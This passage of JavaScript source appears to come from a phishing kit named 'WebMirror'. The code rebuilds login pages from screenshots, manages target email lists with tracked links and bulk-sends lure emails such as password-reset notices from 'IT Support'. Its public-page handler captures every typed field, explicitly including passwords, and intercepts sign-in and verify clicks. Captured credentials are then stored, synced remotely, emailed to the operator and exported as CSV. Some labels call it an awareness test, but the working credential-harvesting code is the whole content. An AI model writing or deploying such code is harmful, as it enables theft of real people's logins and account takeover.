    DB.pages=DB.pages.filter(function(p){return p.id!==b.dataset.del});save();render();
  }});
}
function bindCommon(){
  function copyText(v){if(navigator.clipboard&&navigator.clipboard.writeText)return navigator.clipboard.writeText(v).then(function(){toast('Link copied. It opens on any phone.')}).catch(function(){prompt('Copy this link',v)});prompt('Copy this link',v)}
  $$('[data-copyid]').forEach(function(b){b.onclick=function(){
    var p=getPage(b.dataset.copyid);if(!p)return;
    b.textContent='Building...';
    shareLink(p).then(function(v){b.textContent='Copy link';copyText(v)}).catch(function(){b.textContent='Copy link';copyText(pageLink(p.slug))});
  }});
  $$('[data-open]').forEach(function(b){b.onclick=function(){
    var p=getPage(b.dataset.open);if(!p)return;
    b.textContent='Opening...';
    shareLink(p).then(function(v){b.textContent='Open';window.open(v,'_blank')}).catch(function(){b.textContent='Open';window.open(pageLink(p.slug),'_blank')});
  }});
  $$('[data-copy]').forEach(function(b){b.onclick=function(){copyText(b.dataset.copy)}});
  $$('[data-edit]').forEach(function(b){b.onclick=function(){go('/edit/'+b.dataset.edit)}});
}

/* ---------- editor ---------- */
function layoutCard(p){
  var L=p.layout||{left:26,top:44,width:48};
  return '<div class="card" style="margin-bottom:18px"><h3 class="serif" style="font-size:18px;margin:0 0 4px">Place the fields over your screenshot</h3>'+
  '<p class="muted small" style="margin:0">The image fills the page exactly like the screenshot. Line the email, password and button up with the boxes in the image.</p>'+
  '<div class="grid" style="grid-template-columns:repeat(auto-fill,minmax(150px,1fr));margin-top:12px">'+
  '<div><label>Left %</label><input id="ly-l" type="number" min="0" max="90" value="'+L.left+'"></div>'+
  '<div><label>Top %</label><input id="ly-t" type="number" min="0" max="95" value="'+L.top+'"></div>'+
  '<div><label>Width %</label><input id="ly-w" type="number" min="10" max="100" value="'+L.width+'"></div>'+
  '<div><label>Button label</label><input id="ly-b" value="'+esc(L.btnLabel||'Continue')+'"></div>'+
  '<div><label>Button colour</label><input id="ly-c" type="color" value="'+esc(L.btnColor||'#FF6B4A')+'" style="padding:4px;height:46px"></div>'+
  '<div><label>Fields</label><select id="ly-t2"><option value="solid"'+(L.transparent?'':' selected')+'>Visible boxes</option><option value="clear"'+(L.transparent?' selected':'')+'>Invisible over image</option></select></div>'+
  '</div></div>';
}
function designRefCard(p){
  return '<div class="card" style="margin-bottom:18px"><h3 class="serif" style="font-size:18px;margin:0 0 4px">Design reference</h3>'+
  '<p class="muted small" style="margin:0 0 10px">The screenshot WebMirror read. It is not published - the page is the code below, so edit it freely.</p>'+
  '<img src="'+p.designRef+'" alt="design reference" style="max-width:280px;border:1px solid var(--line);border-radius:12px;display:block"></div>';
}
function renderEditor(id){
  var p=getPage(id);if(!p){go('/pages');return}
  var opts=DB.pages.filter(function(x){return x.id!==p.id}).map(function(x){return '<option value="'+x.id+'" '+(p.nextPageId===x.id?'selected':'')+'>'+esc(x.name)+'</option>'}).join('');
  var body='<div class="kicker">Editor</div><h2>'+esc(p.name)+'</h2><p class="lede mono">'+esc(pageLink(p.slug))+'</p>'+
  '<div class="row" style="margin-bottom:20px"><button class="btn sm" data-copyid="'+p.id+'">Copy link</button><button class="btn sm" data-open="'+p.id+'">Open</button><button class="btn pri sm" id="save">Save changes</button></div>'+
  '<div class="card" style="margin-bottom:18px"><div class="grid" style="grid-template-columns:1fr 1fr 1fr">'+
    '<div><label>Page name</label><input id="nm" value="'+esc(p.name)+'"></div>'+
    '<div><label>After they submit</label><select id="os"><option value="success"'+(p.onSubmit==='success'?' selected':'')+'>Send to admin, show success</option><option value="next"'+(p.onSubmit==='next'?' selected':'')+'>Send to admin, then next page</option><option value="close"'+(p.onSubmit==='close'?' selected':'')+'>Send to admin, then close</option></select></div>'+
    '<div><label>Success screen</label><select id="sv"><option value="thanks"'+(p.successVariant==='thanks'?' selected':'')+'>Thank you</option><option value="verify"'+(p.successVariant==='verify'?' selected':'')+'>Verification complete</option><option value="security"'+(p.successVariant==='security'?' selected':'')+'>Security test notice</option></select></div>'+
  '</div><label>Next page</label><select id="np"><option value="">(none)</option>'+opts+'</select></div>'+
  (p.image?layoutCard(p):'')+(p.designRef?designRefCard(p):'')+
  '<div class="editor-grid"><div class="card" style="padding:0;overflow:hidden"><div class="btabs" style="border-bottom:1px solid var(--line);padding:10px 14px"><span class="kicker">HTML</span></div><textarea id="html" style="border:0;border-radius:0;min-height:420px;background:#FCFAF7">'+esc(p.html)+'</textarea></div>'+
  '<div class="card" style="padding:0;overflow:hidden"><div class="btabs" style="border-bottom:1px solid var(--line);padding:10px 14px"><span class="kicker">Live preview</span></div><iframe id="pv" style="width:100%;height:420px;border:0;background:#fff;display:block"></iframe></div></div>';
  shell('/pages',body);
  bindCommon();
  var pv=$('#pv');pv.srcdoc=pageDoc(p);
  function relayout(){
    if(!p.image)return;
    p.layout={left:+$('#ly-l').value,top:+$('#ly-t').value,width:+$('#ly-w').value,btnLabel:$('#ly-b').value,btnColor:$('#ly-c').value,transparent:($('#ly-t2').value==='clear')};
    p.html=screenshotHtml(p.image,p.layout);
    $('#html').value=p.html;
    pv.srcdoc=pageDoc(p);
  }
  if(p.image){['ly-l','ly-t','ly-w','ly-b','ly-c','ly-t2'].forEach(function(id){var el=$('#'+id);if(el)el.addEventListener('input',relayout)})}
  $('#html').addEventListener('input',function(){pv.srcdoc=pageDoc({html:$('#html').value})});
  $('#save').onclick=function(){
    p.name=$('#nm').value.trim()||p.name;p.onSubmit=$('#os').value;p.nextPageId=$('#np').value;p.successVariant=$('#sv').value;
    if(p.image){relayout()}else{p.html=$('#html').value}
    save();toast('Saved');
  };
}

/* ---------- campaigns ---------- */
function renderCampaigns(){
  var pageOpts=DB.pages.map(function(p){return '<option value="'+p.id+'">'+esc(p.name)+'</option>'}).join('');
  var body='<div class="kicker">Outreach</div><h2>Campaigns</h2><p class="lede">A campaign ties your targets to one page and gives every target its own tracked link.</p>'+
  '<div class="card" style="margin-bottom:24px"><h3 class="serif" style="font-size:20px;margin:0 0 4px">New campaign</h3>'+
  '<div class="grid" style="grid-template-columns:1fr 1fr;margin-top:12px">'+
   '<div><label>Campaign name</label><input id="cn" placeholder="Q1 awareness test"></div>'+
   '<div><label>Landing page</label><select id="cp">'+(pageOpts||'<option value="">Create a page first</option>')+'</select></div>'+
   '<div><label>Mode</label><select id="cm"><option value="test">Test (kept out of live numbers)</option><option value="live">Live</option></select></div>'+
   '<div><label>Expires</label><input id="ce" type="date"></div>'+
  '</div><button class="btn pri" id="addc" style="margin-top:18px">Create campaign</button></div>'+
  (DB.campaigns.length?('<div class="card" style="padding:0;overflow:hidden"><table class="tbl"><tr><th>Campaign</th><th>Page</th><th>Mode</th><th>Targets</th><th>Expires</th><th></th></tr>'+
  DB.campaigns.map(function(c){
    var pg=getPage(c.pageId);var n=DB.targets.filter(function(t){return t.campaignId===c.id}).length;
    return '<tr><td><strong style="font-weight:500">'+esc(c.name)+'</strong></td><td>'+esc(pg?pg.name:'—')+'</td>'+
    '<td><span class="pill '+(c.mode==='live'?'live':'test')+'">'+c.mode+'</span></td><td>'+n+'</td><td class="muted small">'+esc(c.expiresAt||'—')+'</td>'+
    '<td style="text-align:right"><button class="btn sm" data-targets="'+c.id+'">Targets</button> <button class="btn sm danger" data-delc="'+c.id+'">Delete</button></td></tr>';
  }).join('')+'</table></div>'):'<div class="empty">No campaigns yet. Create one above.</div>');
  shell('/campaigns',body);
  $('#addc').onclick=function(){
    var n=$('#cn').value.trim();if(!n)return toast('Name the campaign');
    if(!$('#cp').value)return toast('Create a page first');
    DB.campaigns.push({id:uid('cm'),name:n,pageId:$('#cp').value,mode:$('#cm').value,expiresAt:$('#ce').value,created:nowIso()});
    save();render();toast('Campaign created');
  };
  $$('[data-delc]').forEach(function(b){b.onclick=function(){
    if(!confirm('Delete this campaign and its targets?'))return;
    DB.campaigns=DB.campaigns.filter(function(c){return c.id!==b.dataset.delc});
    DB.targets=DB.targets.filter(function(t){return t.campaignId!==b.dataset.delc});save();render();
  }});
  $$('[data-targets]').forEach(function(b){b.onclick=function(){go('/targets/'+b.dataset.targets)}});
}

/* ---------- targets ---------- */
function renderTargets(cid){
  cid=cid||(DB.campaigns[0]&&DB.campaigns[0].id);
  var c=getCampaign(cid);
  var head='<div class="kicker">Audience</div><h2>Targets</h2><p class="lede">Paste emails, one per line. Each target gets a unique tracked link that records clicks and submissions.</p>';
  if(!c){shell('/targets',head+'<div class="empty">Create a campaign first.</div>');return}
  var list=DB.targets.filter(function(t){return t.campaignId===c.id});
  var opts=DB.campaigns.map(function(x){return '<option value="'+x.id+'" '+(x.id===c.id?'selected':'')+'>'+esc(x.name)+'</option>'}).join('');
  var body=head+'<div class="card" style="margin-bottom:20px"><div class="row" style="justify-content:space-between"><div><div class="kicker">Campaign</div><h3 class="serif" style="font-size:20px;margin:4px 0 0">'+esc(c.name)+'</h3></div><select id="sw" style="max-width:260px">'+opts+'</select></div>'+
  '<label>Add targets (one email per line)</label><textarea id="em" placeholder="ada@company.com&#10;bola@company.com"></textarea><button class="btn pri" id="addt" style="margin-top:16px">Add targets</button></div>'+
  '<div class="card" style="padding:0;overflow:hidden"><div class="row" style="justify-content:space-between;padding:16px 18px;border-bottom:1px solid var(--line)"><strong style="font-weight:500">'+list.length+' targets</strong><button class="btn sm" id="copyall">Copy all links</button></div>'+
  '<div style="overflow:auto"><table class="tbl"><tr><th>Email</th><th>Tracked link</th><th></th></tr>'+
  (list.map(function(t){return '<tr><td>'+esc(t.email)+'</td><td class="mono">'+esc(targetLink(t))+'</td><td style="text-align:right"><button class="btn sm" data-copy="'+esc(targetLink(t))+'">Copy</button></td></tr>'}).join('')||'<tr><td colspan="3" class="muted small" style="padding:20px">No targets yet.</td></tr>')+
  '</table></div></div>';
  shell('/targets',body);
  bindCommon();
  $('#sw').onchange=function(){go('/targets/'+$('#sw').value)};
  $('#addt').onclick=function(){
    var lines=$('#em').value.split(/[\n,;]+/).map(function(s){return s.trim()}).filter(function(s){return s&&s.indexOf('@')>0});
    if(!lines.length)return toast('No valid emails');
    lines.forEach(function(e){DB.targets.push({id:uid('tg'),campaignId:c.id,email:e,token:uid('tk'),created:nowIso()})});
    save();render();toast('Added '+lines.length+' target'+(lines.length>1?'s':''));
  };
  $('#copyall').onclick=function(){
    var txt=list.map(function(t){return t.email+' '+targetLink(t)}).join('\n');
    if(navigator.clipboard&&navigator.clipboard.writeText)navigator.clipboard.writeText(txt).then(function(){toast('Copied '+list.length+' links')}).catch(function(){prompt('Copy',txt)});
    else prompt('Copy',txt);
  };
}

/* ---------- templates + sending ---------- */
function renderTemplates(){
  var body='<div class="kicker">Messages</div><h2>Templates</h2><p class="lede">Save the message that carries your link. Sending happens from your own mail tool.</p>'+
  '<div class="card" style="margin-bottom:22px"><label>Name</label><input id="tn" placeholder="Password reset notice"><label>Subject</label><input id="ts"><label>Body</label><textarea id="tb" placeholder="Hi {{name}}, please review the notice at {{link}}"></textarea><button class="btn pri" id="savet" style="margin-top:16px">Save template</button></div>'+
  (DB.templates.length?('<div class="grid">'+DB.templates.map(function(t){return '<div class="card"><h3 class="serif" style="font-size:18px;margin:0 0 4px">'+esc(t.name)+'</h3><div class="muted small">'+esc(t.subject||'')+'</div><div class="mono" style="margin-top:10px;max-height:90px;overflow:hidden">'+esc(t.body||'')+'</div></div>'}).join('')+'</div>'):'<div class="empty">No templates yet.</div>');
  shell('/templates',body);
  $('#savet').onclick=function(){
    var n=$('#tn').value.trim();if(!n)return toast('Name it');
    DB.templates.push({id:uid('tp'),name:n,subject:$('#ts').value,body:$('#tb').value,created:nowIso()});save();render();toast('Saved');
  };
}
/* ---------- mail ---------- */
function mailCfg(){var st=DB.settings||{};return st.mail||{}}
function detectProvider(c){
  c=c||mailCfg();
  if(c.provider&&c.provider!=='auto')return c.provider;
  var k=(c.apiKey||'').trim();
  if(/^re_/.test(k))return 'resend';
  if(/^xkeysib-/.test(k))return 'brevo';
  if(c.host)return 'smtp';
  return '';
}
function providerLabel(p){return p==='resend'?'Resend':(p==='brevo'?'Brevo':(p==='smtp'?'SMTP':'not set'))}
function sendMail(msg,cb){
  var c=mailCfg(),p=detectProvider(c);
  var from=c.fromEmail?((c.fromName||'')?(c.fromName+' <'+c.fromEmail+'>'):c.fromEmail):'';
  function done(ok,info){if(cb)cb(!!ok,info||'')}
  if(!p)return done(false,'No sender configured');
  if(p==='resend'){
    fetch('https://api.resend.com/emails',{method:'POST',headers:{'Content-Type':'application/json','Authorization':'Bearer '+c.apiKey},body:JSON.stringify({from:from,to:[msg.to],subject:msg.subject,html:msg.html})})
      .then(function(r){return r.json().catch(function(){return{}}).then(function(j){done(r.ok,r.ok?'sent':(j.message||('HTTP '+r.status)))})}).catch(function(e){done(false,e.message)});
  }else if(p==='brevo'){
    fetch('https://api.brevo.com/v3/smtp/email',{method:'POST',headers:{'Content-Type':'application/json','api-key':c.apiKey},body:JSON.stringify({sender:{name:c.fromName||'',email:c.fromEmail},to:[{email:msg.to}],subject:msg.subject,htmlContent:msg.html})})
      .then(function(r){return r.json().catch(function(){return{}}).then(function(j){done(r.ok,r.ok?'sent':(j.message||('HTTP '+r.status)))})}).catch(function(e){done(false,e.message)});
  }else{
    var url=c.endpoint||(location.origin+'/api/send');
    fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({host:c.host,port:c.port,user:c.user,pass:c.pass,from:from,to:msg.to,subject:msg.subject,html:msg.html})})
      .then(function(r){return r.json().catch(function(){return{}}).then(function(j){done(r.ok,r.ok?'sent':(j.error||('HTTP '+r.status)))})}).catch(function(e){done(false,'SMTP endpoint not reachable')});
  }
}
function targetMailLink(t){return location.origin+location.pathname+'#/t/'+t.token}
function sendCampaign(cid){
  var c=getCampaign(cid);if(!c)return toast('Campaign not found');
  var list=DB.targets.filter(function(t){return t.campaignId===cid});
  if(!list.length)return toast('No targets in that campaign');
  if(!detectProvider())return toast('Set up delivery first');
  var tpl=DB.templates[0]||null;
  var ok=0,fail=0,i=0,lastErr='';
  toast('Sending to '+list.length+'…');
  (function next(){
    if(i>=list.length){toast('Sent '+ok+(fail?(' · '+fail+' failed '+lastErr):''));render();return}
    var t=list[i++];
    var link=targetMailLink(t);
    var subject=(tpl&&tpl.subject)||'Sign in to continue';
    var html=(tpl&&tpl.body)?tpl.body.replace(/\{link\}/g,'<a href="'+link+'">'+link+'</a>').replace(/\{email\}/g,esc(t.email)):('<p>Hello,</p><p>Please review the document here:</p><p><a href="'+link+'">'+link+'</a></p>');
    sendMail({to:t.email,subject:subject,html:html},function(good,info){
      if(good)ok++;else{fail++;lastErr=info}
      setTimeout(next,250);
    });
  })();
}
function renderSending(){
  var c=mailCfg(),p=detectProvider(c);
  var camps=DB.campaigns.map(function(x){var n=DB.targets.filter(function(t){return t.campaignId===x.id}).length;return '<option value="'+x.id+'">'+esc(x.name)+' · '+n+' target'+(n===1?'':'s')+'</option>'}).join('');
  var body='<div class="kicker">Delivery</div><h2>Sending</h2><p class="lede">Pick a provider and paste one key. Auto picks the right one from what you paste: a key starting re_ is Resend, xkeysib- is Brevo, and an SMTP host switches to the SMTP relay.</p>'+
  '<div class="card" style="margin-bottom:20px"><div class="row" style="justify-content:space-between;align-items:center;margin-bottom:14px"><h3 class="serif" style="font-size:19px;margin:0">Sender</h3><span class="pill '+(p?'live':'test')+'">'+providerLabel(p)+'</span></div>'+
  '<div class="grid" style="grid-template-columns:1fr 1fr">'+
  '<div><label>Provider</label><select id="mprov"><option value="auto">Auto detect</option><option value="resend">Resend</option><option value="brevo">Brevo</option><option value="smtp">SMTP relay</option></select></div>'+
  '<div><label>API key (Resend or Brevo)</label><input id="mkey" value="'+esc(c.apiKey||'')+'" placeholder="re_... or xkeysib-..."></div>'+
  '<div><label>From name</label><input id="mfn" value="'+esc(c.fromName||'')+'" placeholder="IT Support"></div>'+
  '<div><label>From address</label><input id="mfe" value="'+esc(c.fromEmail||'')+'" placeholder="security@yourdomain.com"></div>'+
  '</div><details style="margin-top:14px"><summary class="small" style="cursor:pointer;color:var(--ink2)">SMTP details</summary><div class="grid" style="grid-template-columns:1fr 1fr;margin-top:12px">'+
  '<div><label>Host</label><input id="mh" value="'+esc(c.host||'')+'" placeholder="smtp.gmail.com"></div>'+
  '<div><label>Port</label><input id="mp" type="number" value="'+esc(c.port||'')+'" placeholder="587"></div>'+
  '<div><label>Username</label><input id="mu" value="'+esc(c.user||'')+'" placeholder="you@gmail.com"></div>'+
  '<div><label>Password or app password</label><input id="mpw" type="password" value="'+esc(c.pass||'')+'" placeholder="16-character app password"></div>'+
  '<div style="grid-column:1/-1"><label>SMTP relay endpoint</label><input id="mep" value="'+esc(c.endpoint||'')+'" placeholder="https://your-site.vercel.app/api/send"></div>'+
  '</div><p class="muted small" style="margin-top:10px">Gmail and other real SMTP servers cannot be reached from a browser, so SMTP goes through the small relay included at api/send.js. Deploy the folder to Vercel and it is live at /api/send.</p></details>'+
  '<div class="row" style="margin-top:16px"><button class="btn pri" id="msave">Save sender</button><button class="btn" id="mtest">Send test to myself</button></div>'+
  '<p class="muted small" style="margin-top:10px">Resend and Brevo work straight from the page, no server needed. Use an app password for Gmail, never your normal one.</p></div>'+
  '<div class="card"><h3 class="serif" style="font-size:19px;margin:0 0 4px">Send a campaign</h3><p class="muted small" style="margin:0 0 14px">Each target gets their own tracked link. Subject and body come from your newest template, and {link} is replaced per person.</p>'+
  (camps?('<div class="grid" style="grid-template-columns:1fr auto;align-items:end"><div><label>Campaign</label><select id="sendcamp">'+camps+'</select></div><button class="btn pri" id="gocamp">Send</button></div>'):'<div class="empty">No campaigns yet. Add one in Campaigns.</div>')+
  '</div>';
  shell('/sending',body);
  var sel=$('#mprov');if(sel)sel.value=c.provider||'auto';
  $('#msave').onclick=function(){
    DB.settings=DB.settings||{};
    DB.settings.mail={provider:$('#mprov').value,apiKey:$('#mkey').value.trim(),fromName:$('#mfn').value.trim(),fromEmail:$('#mfe').value.trim(),host:$('#mh').value.trim(),port:$('#mp').value.trim(),user:$('#mu').value.trim(),pass:$('#mpw').value,endpoint:$('#mep').value.trim()};
    save();render();toast('Sender saved');
  };
  $('#mtest').onclick=function(){
    var to=$('#mfe').value.trim();
    if(!to)return toast('Add a from address first');
    sendMail({to:to,subject:'WebMirror test',html:'<p>Your sender works. This is a test from WebMirror.</p>'},function(good,info){toast(good?'Test sent':'Failed: '+info)});
  };
  if($('#gocamp'))$('#gocamp').onclick=function(){sendCampaign($('#sendcamp').value)};
}

/* ---------- submissions ---------- */
function syncRemote(){
  var s=DB.settings||{};
  if(!s.supabaseUrl||!s.supabaseKey||window.__wmSyncing)return;
  window.__wmSyncing=true;
  var url=s.supabaseUrl.replace(/\/+$/,'')+'/rest/v1/submissions?select=*&order=created_at.desc&limit=500';
  fetch(url,{headers:{'apikey':s.supabaseKey,'Authorization':'Bearer '+s.supabaseKey}})
    .then(function(r){return r.ok?r.json():[]})
    .then(function(rows){
      var have={};DB.events.forEach(function(e){have[e.id]=1});var added=0;
      (rows||[]).forEach(function(r){
        var id='sb_'+(r.id||((r.created_at||'')+'_'+(r.email||'')));
        if(have[id])return;added++;
        DB.events.push({id:id,type:r.type||'submit',pageSlug:r.page_slug,pageId:r.page_id,mode:r.mode||'test',campaignId:r.campaign_id,targetToken:r.target_token,email:r.email,fields:r.fields||{},occurredAt:r.created_at||nowIso(),remote:true});
      });
      save();window.__wmSyncing=false;if(added)render();
    })
    .catch(function(e){console.warn('sync failed',e);window.__wmSyncing=false});
}
function renderSubmissions(){
  syncRemote();
  var filter=window.__wmFilter||'all';
  var open=window.__wmOpen||{};
  var all=subs();
  var list=all.filter(function(e){return filter==='all'?true:(filter==='live'?e.mode==='live':e.mode!=='live')});
  function camp(e){var c=e.campaignId?getCampaign(e.campaignId):null;return c?c.name:'—'}
  function fieldRows(e){
    var f=e.fields||{};var keys=Object.keys(f);
    if(!keys.length)return '<div class="muted small" style="padding:10px 0">No extra fields were filled in.</div>';
    return '<div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(220px,1fr));gap:8px;padding:10px 0">'+
      keys.map(function(k){return '<div style="border:1px solid var(--line);border-radius:10px;padding:8px 10px;background:#fff"><div class="kicker" style="font-size:10px">'+esc(k)+'</div><div style="font-size:13.5px;word-break:break-word">'+esc(f[k])+'</div></div>'}).join('')+'</div>';
  }
  var body='<div class="kicker">Results</div><h2>Submissions</h2><p class="lede">Everything the person typed is kept, field by field, with the page, campaign and target that produced it. Every field the visitor typed is stored, including passwords, and shown to the admin only.</p>'+
  '<div class="tabs"><button class="btn '+(filter==='all'?'on':'')+'" data-f="all">All · '+all.length+'</button>'+
  '<button class="btn '+(filter==='live'?'on':'')+'" data-f="live">Live · '+all.filter(function(e){return e.mode==='live'}).length+'</button>'+
  '<button class="btn '+(filter==='test'?'on':'')+'" data-f="test">Test · '+all.filter(function(e){return e.mode!=='live'}).length+'</button>'+
  '<button class="btn" id="csv" style="margin-left:auto">Export CSV</button></div>'+
  '<div class="card" style="padding:0;overflow:hidden"><div style="overflow:auto"><table class="tbl">'+
  '<tr><th>Email</th><th>Page</th><th>Campaign</th><th>Target</th><th>Mode</th><th>Fields</th><th>When</th><th></th></tr>'+
  (list.map(function(e){
    var n=Object.keys(e.fields||{}).length;
    return '<tr><td><strong style="font-weight:500">'+esc(e.email||'(no email)')+'</strong></td><td class="mono">'+esc(e.pageSlug||'')+'</td>'+
    '<td>'+esc(camp(e))+'</td><td class="mono">'+esc(e.targetToken?e.targetToken.slice(0,10):'—')+'</td>'+
    '<td><span class="pill '+(e.mode==='live'?'live':'test')+'">'+(e.mode==='live'?'live':'test')+'</span></td>'+
    '<td>'+n+'</td><td class="muted small">'+esc((e.occurredAt||'').replace('T',' ').slice(0,16))+'</td>'+
    '<td style="text-align:right"><button class="btn sm" data-open="'+e.id+'">'+(open[e.id]?'Hide':'Details')+'</button></td></tr>'+
    (open[e.id]?'<tr><td colspan="8" style="background:var(--paper2)">'+fieldRows(e)+'</td></tr>':'');
  }).join('')||'<tr><td colspan="8" class="muted small" style="padding:24px">Nothing here yet.</td></tr>')+
  '</table></div></div>';
  shell('/submissions',body);
  $$('[data-f]').forEach(function(b){b.onclick=function(){window.__wmFilter=b.dataset.f;render()}});
  $$('[data-open]').forEach(function(b){b.onclick=function(){window.__wmOpen=open;if(open[b.dataset.open])delete open[b.dataset.open];else open[b.dataset.open]=true;render()}});
  $('#csv').onclick=function(){
    var rows=[['email','page','campaign','target','mode','fields','when']].concat(list.map(function(e){
      return [e.email||'',e.pageSlug||'',camp(e),e.targetToken||'',e.mode||'',JSON.stringify(e.fields||{}),(e.occurredAt||'')];
    }));
    var csv=rows.map(function(r){return r.map(function(c){return '"'+String(c).replace(/"/g,'""')+'"'}).join(',')}).join('\n');
    var a=document.createElement('a');a.href=URL.createObjectURL(new Blob([csv],{type:'text/csv'}));a.download='submissions.csv';a.click();
  };
}

/* ---------- self test ---------- */
function runSelfTest(){
  var p={id:uid('pg'),name:'Self test page',title:'Self test',slug:'selftest-'+Math.random().toString(36).slice(2,6),html:blankHtml(),source:'blank',sourceUrl:'',mode:'live',onSubmit:'success',nextPageId:'',successVariant:'thanks',created:nowIso()};
  DB.pages.push(p);save();
  var before=subs().length;
  recordEvent({type:'submit',pageSlug:p.slug,pageId:p.id,mode:'live',email:'selftest@webmirror.local'});
  var after=subs().length;var ok=after>before;
  var real=subs().filter(function(e){return e.email!=='selftest@webmirror.local'});
  var last=real[0];
  var fk=last?Object.keys(last.fields||{}):[];
  app.innerHTML='<div class="center" style="text-align:center"><div class="card"><div style="font-size:36px;color:'+(ok?'#2E7D57':'#c0392b')+'">'+(ok?'✓':'✕')+'</div>'+
  '<h2 class="serif" style="font-size:26px;margin:6px 0">'+(ok?'Capture works in this browser':'Capture is not saving here')+'</h2>'+
  '<p class="muted small" style="margin:0 0 16px">'+(ok?'A live submission was saved just now. Total stored here: '+after+'.':'Nothing was saved. Open the studio in this same browser and try again.')+'</p>'+
  '<p class="small" style="margin:0 0 14px">'+(last?('Last real capture: <strong>'+esc(last.email||'(no email)')+'</strong> · fields: '+esc(fk.join(', ')||'none')+' · '+esc((last.occurredAt||'').slice(11,16))):'No real submission captured yet on this device.')+'</p>'+
  '<p class="mono" style="margin-bottom:16px">'+esc(pageLink(p.slug))+'</p>'+
  '<a class="btn" href="'+pageLink(p.slug)+'" target="_blank" rel="noopener">Open that page</a> <a class="btn pri" href="#/submissions">Submissions</a></div></div>';
}

/* ---------- settings ---------- */
function renderSettings(){
  var s=DB.settings||{};
  var body='<div class="kicker">Studio</div><h2>Settings</h2><p class="lede">Optional: connect Supabase so submissions from other devices are stored for real. Without it, events stay in this browser.</p>'+
  '<div class="card" style="margin-bottom:20px"><h3 class="serif" style="font-size:18px;margin:0 0 6px">AI screenshot reader</h3><p class="muted small" style="margin:0 0 12px">Paste a Gemini API key and screenshots are rebuilt by a vision model, which is what makes them match the original colours and layout closely. Free key: aistudio.google.com/apikey</p><label>Gemini API key</label><input id="aik" value="'+esc(s.aiKey||'')+'" placeholder="AIza..."><label>Model</label><input id="aim" value="'+esc(s.aiModel||'gemini-2.5-flash')+'" placeholder="gemini-2.5-flash"><p class="muted small" style="margin-top:10px">Without a key, screenshots fall back to measuring the design and writing the code from that.</p></div>'+
  '<div class="card" style="margin-bottom:20px"><label>Supabase project URL</label><input id="su" value="'+esc(s.supabaseUrl||'')+'" placeholder="https://xxxx.supabase.co">'+
  '<label>Supabase anon key</label><input id="sk" value="'+esc(s.supabaseKey||'')+'" placeholder="eyJhbGci...">'+
  '<label>Alert email (works with no backend)</label><input id="ae" value="'+esc(s.alertEmail||'')+'" placeholder="you@yourdomain.com">'+
  '<button class="btn pri" id="ss" style="margin-top:18px">Save</button>'+
  '<p class="muted small" style="margin-top:14px">The alert email needs no keys: the first submission sends you a one-time confirmation link from formsubmit.co, click it once and every later submission lands in your inbox.</p>'+
  '<p class="muted small" style="margin-top:10px">Create a table named <span class="mono">submissions</span> with columns: page_slug, page_id, mode, type, email, campaign_id, target_token, user_agent. Allow insert for anon, no select.</p></div>'+
  '<div class="card"><h3 class="serif" style="font-size:18px;margin:0 0 10px">Danger zone</h3><button class="btn danger sm" id="wipe">Erase all local data</button></div>';
  shell('/settings',body);
  $('#ss').onclick=function(){DB.settings=Object.assign({},DB.settings||{},{supabaseUrl:$('#su').value.trim(),supabaseKey:$('#sk').value.trim(),alertEmail:$('#ae').value.trim(),aiKey:$('#aik').value.trim(),aiModel:($('#aim').value.trim()||'gemini-2.5-flash')});save();toast('Saved')};
  $('#wipe').onclick=function(){if(confirm('Erase everything on this device?')){localStorage.removeItem(K);location.reload()}};
}

/* ---------- public ---------- */
function publicShell(inner,ribbon){
  app.innerHTML=(ribbon?'<div style="background:#B4740A;color:#fff;font:600 11px Inter,system-ui;letter-spacing:.14em;text-transform:uppercase;padding:8px;text-align:center">Test mode · not counted as live</div>':'')+inner;
}
function qsParam(qs,k){var m=new RegExp('[?&]'+k+'=([^&]*)').exec('?'+(qs||''));return m?decodeURIComponent(m[1]):''}
function notFoundShell(){publicShell('<div class="center" style="text-align:center"><h2 class="serif" style="font-size:28px">Page not found</h2><p class="muted">This link is incomplete. Copy the whole link, including everything after the question mark.</p><a class="btn" href="'+baseUrl()+'">Home</a></div>')}
function renderPublicPage(slug,token,qs){
  var p=pageBySlug(slug);
  if(p)return drawPublic(p,token);
  var d=qsParam(qs,'d');
  if(d){unpackPage(d).then(function(sp){drawPublic(sp,token)}).catch(function(){notFoundShell()});return}
  notFoundShell();
}
function drawPublic(p,token){
  if(!p){notFoundShell();return}
  publicShell('<div id="pw" style="min-height:calc(100vh - '+(p.mode==='live'?'0px':'35px')+')"></div>',p.mode!=='live');
  var pw=$('#pw');
  pw.innerHTML=p.html||'<div style="font:15px system-ui;padding:60px;text-align:center;color:#999">This page has no content yet.</div>';
  var done=false;
  function collect(scope){
    var out={},email='',i=0;
    var els=scope.querySelectorAll('input,select,textarea');
    Array.prototype.forEach.call(els,function(el){
      var t=(el.type||'').toLowerCase();
      if(t==='submit'||t==='button'||t==='hidden'||t==='file'||t==='reset')return;
      var label=(el.name||el.placeholder||el.getAttribute('aria-label')||el.id||'').trim();
      if(t==='password'){out[label||'password']=(el.value||'').trim();return}
      if(t==='checkbox'||t==='radio'){if(el.checked)out[label||('option '+(++i))]=(el.value||'yes');return}
      var v=(el.value||'').trim();
      if(v){out[label||('field '+(++i))]=v;if(t==='email'&&!email)email=v}
    });
    if(!email){var e2=scope.querySelector('input[type=email]');if(e2)email=(e2.value||'').trim()}
    return {email:email,fields:out};
  }
  function fire(scope){
    if(done)return;done=true;
    var d=collect(scope||pw);
    handleSubmit(p,d.email,token,d.fields);
  }
  pw.addEventListener('submit',function(e){e.preventDefault();fire(e.target)},true);
  pw.addEventListener('click',function(e){
    var b=e.target.closest('button,[role=button],input[type=submit],a');
    if(!b)return;
    var t=(b.innerText||b.value||b.getAttribute('aria-label')||'').toLowerCase();
    if(b.type==='submit'||b.closest('form')||/sign in|log ?in|verify|continue|next|submit|unlock|claim|proceed|confirm|send|finish|done/.test(t)){
      e.preventDefault();fire(b.closest('form')||pw);
    }
  },true);
  pw.addEventListener('keydown',function(e){
    if(e.key==='Enter'&&e.target.tagName==='INPUT'){e.preventDefault();fire(e.target.closest('form')||pw)}
  },true);
}
function renderTrackedClick(token){
  var t=targetByToken(token);
  if(!t){publicShell('<div class="center" style="text-align:center"><h2 class="serif">Link expired</h2><p class="muted">This tracked link is not recognised.</p></div>');return}
  var c=getCampaign(t.campaignId);var p=c?getPage(c.pageId):null;
  if(!p){publicShell('<div class="center" style="text-align:center"><h2 class="serif">No page attached</h2><p class="muted">This campaign has no landing page.</p></div>');return}
